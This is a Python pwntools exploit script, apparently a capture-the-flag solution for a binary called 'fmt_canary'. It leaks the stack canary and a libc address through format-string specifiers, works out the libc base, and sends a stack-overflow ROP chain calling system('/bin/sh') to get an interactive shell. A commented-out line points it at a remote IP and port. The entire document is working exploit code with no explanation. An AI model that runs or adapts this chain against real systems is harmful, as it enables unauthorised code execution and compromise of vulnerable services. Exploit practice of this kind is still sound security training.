from pwn import *
context(arch = 'amd64', os = 'linux', log_level = 'debug')


elf = ELF('./fmt_canary')
io = process('./fmt_canary')
#io = remote('8.147.132.32', 36002)
#libc = ELF('./libc.so.6')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')


io.recv()
payload = b'%11$p'
#gdb.attach(io)
io.send(payload)
canary = int(io.recv(18), 16)
success('canary -> ' + hex(canary))

payload = b'%33$p'
#gdb.attach(io)
io.send(payload)
io.recv(14)
start_main_139 = int(io.recv(14), 16)
success('start_main_139 -> ' + hex(start_main_139))
libc_base = start_main_139 - libc.symbols['__libc_start_main'] - 139
success('libc_base -> ' + hex(libc_base))

io.send(b"end\n")

#remote
#pop_rdi = libc_base + 0x000000000002a3e5
#local
pop_rdi = libc_base + 0x000000000010f78b
ret_addr = 0x000000000040101a

system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))

io.recv()
payload = cyclic(0x30-0x8) + p64(canary) + p64(0) + p64(ret_addr) + p64(pop_rdi) + p64(binsh) + p64(system)
io.send(payload)

io.interactive()